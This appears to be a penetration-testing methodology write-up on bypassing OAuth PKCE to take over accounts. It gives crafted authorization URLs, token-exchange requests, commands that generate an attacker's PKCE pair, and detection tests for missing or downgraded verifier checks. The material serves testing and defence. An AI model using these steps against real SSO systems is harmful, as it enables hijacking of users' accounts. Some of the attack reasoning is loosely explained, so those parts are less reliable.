# PKCE Bypass Leading to Account Takeover

## Overview

PKCE (Proof Key for Code Exchange) is security extension to OAuth 2.0 authorization code flow preventing code interception attacks. `code_challenge` cryptographically binds authorization code to session that requested it. When server allows `code_challenge` to be attacker-controlled — via URL parameter injection, open redirect, or shared authorization endpoint — resulting code is bound to attacker's PKCE pair rather than legitimate client's. If victim has active SSO session, attacker can exchange code for valid access token without knowing victim's credentials.

## Indicators of Vulnerability

- Authorization endpoint accepts `code_challenge` as URL parameter without binding it to initiating session
- Token exchange accepts `code_verifier` not corresponding to `code_challenge` stored with issued code
- Token exchange issues tokens when `code_verifier` omitted entirely despite `code_challenge_method=S256`
- Authorization endpoint accepts `code_challenge_method=plain`, reducing challenge to verifier itself (no hashing)
- Open redirect or parameter injection exists in OAuth flow allowing attacker to substitute their `code_challenge`

## Exploitation Methodology

**Normal PKCE flow (for reference):**
```
1. Client generates:  code_verifier (cryptographically random secret)
2. Client computes:   code_challenge = Base64url(SHA256(code_verifier))
3. Authorization request includes: code_challenge + code_challenge_method=S256
4. Server stores:     code_challenge bound to issued authorization code
5. Token exchange includes: code_verifier
6. Server validates: Base64url(SHA256(code_verifier)) == stored code_challenge
   → Proves token requester is same entity that initiated authorization
```

**Attack flow when code_challenge is attacker-controlled:**

1. Attacker generates own `code_verifier` and `code_challenge` pair.
2. Attacker crafts authorization URL containing their `code_challenge`.
3. Victim follows crafted URL w/ active SSO session. SSO auto-approves if trust pre-established.
4. Server issues authorization code bound to **attacker's** `code_challenge`.
5. Attacker receives authorization code (via redirect URI they control or by intercepting).
6. Attacker exchanges code using their `code_verifier` — `SHA256(attacker_verifier) == attacker_challenge` validates.
7. Attacker receives valid access token for victim's account.

**Ways to influence code_challenge:**
- Open redirect on authorization endpoint allows attacker to forward code to their own server.
- Authorization URL constructed from victim-controlled redirect flow where parameters pass through unvalidated.
- Code appears in `Referer` header when victim's browser loads resource on redirect page.

## Example Requests and Responses

### Step 1 — Generate Attacker PKCE Pair

```bash
code_verifier=$(openssl rand -base64 32 | tr -d '=+/' | head -c 43)
code_challenge=$(echo -n "$code_verifier" | openssl dgst -sha256 -binary | base64 | tr '+/' '-_' | tr -d '=')

echo "code_verifier:  $code_verifier"
echo "code_challenge: $code_challenge"
```

### Step 2 — Craft Authorization URL with Attacker's code_challenge

```
https://sso.target.example.com/oauth/authorize?
  client_id=APPLICATION_CLIENT_ID
  &response_type=code
  &redirect_uri=https://target.example.com/callback
  &state=ATTACKER_STATE
  &code_challenge=ATTACKER_CODE_CHALLENGE
  &code_challenge_method=S256

# Victim follows this URL while SSO session is active
# SSO auto-approves → callback fires:
# https://target.example.com/callback?code=AUTHORIZATION_CODE
```

### Step 3 — Exchange Authorization Code Using Attacker's code_verifier

```http
POST /oauth/token HTTP/1.1
Host: sso.target.example.com
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code
&code=AUTHORIZATION_CODE
&code_verifier=ATTACKER_CODE_VERIFIER
&redirect_uri=https://target.example.com/callback
&client_id=APPLICATION_CLIENT_ID

# Vulnerable server response:
HTTP/1.1 200 OK
{
  "access_token": "<victim_access_token>",
  "token_type": "Bearer",
  "scope": "openid profile email"
}
```

### Detection Tests

**Test 1 — Mismatched code_verifier:**

```http
POST /oauth/token HTTP/1.1
Host: sso.target.example.com
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code
&code=AUTHORIZATION_CODE_FROM_S256_FLOW
&code_verifier=WRONG_VERIFIER_THAT_DOES_NOT_MATCH
&redirect_uri=https://target.example.com/callback
&client_id=APPLICATION_CLIENT_ID

# If HTTP 200 and access_token returned → PKCE validation not enforced
```

**Test 2 — Omit code_verifier entirely:**

```http
POST /oauth/token HTTP/1.1
Host: sso.target.example.com
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code
&code=AUTHORIZATION_CODE_FROM_S256_FLOW
&redirect_uri=https://target.example.com/callback
&client_id=APPLICATION_CLIENT_ID

# If HTTP 200 → PKCE not enforced at all
```

**Test 3 — PKCE downgrade to plain method:**

```
# In authorization request, substitute:
# code_challenge_method=plain
# code_challenge=<any_random_string>  (same value as code_verifier — no hashing)
#
# In token exchange:
# code_verifier=<same_random_string>
#
# If server accepts plain method → challenge equals verifier, simplifying attack
```

## Validation and Impact Demonstration

- Confirm access token obtained via forged `code_verifier` is valid by calling `/api/userinfo` or `/api/me` and observing victim's account details.
- Confirm attack requires victim to follow crafted link but NOT their credentials.
- Demonstrate PKCE downgrade path if `plain` method accepted.

## Key Takeaways

- PKCE binds authorization code to session that requested it; if `code_challenge` is attacker-controlled, binding is broken.
- Missing or non-enforced `code_verifier` check on token endpoint completely negates PKCE protection — always test both mismatched verifier and omitted verifier.
- `code_challenge_method=plain` is insecure — challenge equals verifier w/ no one-way function; only `S256` should be accepted.
- SSO auto-approval amplifies impact by removing need to trick victim into approving OAuth grant.
- Open redirects on authorization endpoints are especially dangerous — allow redirecting authorization code to arbitrary server.
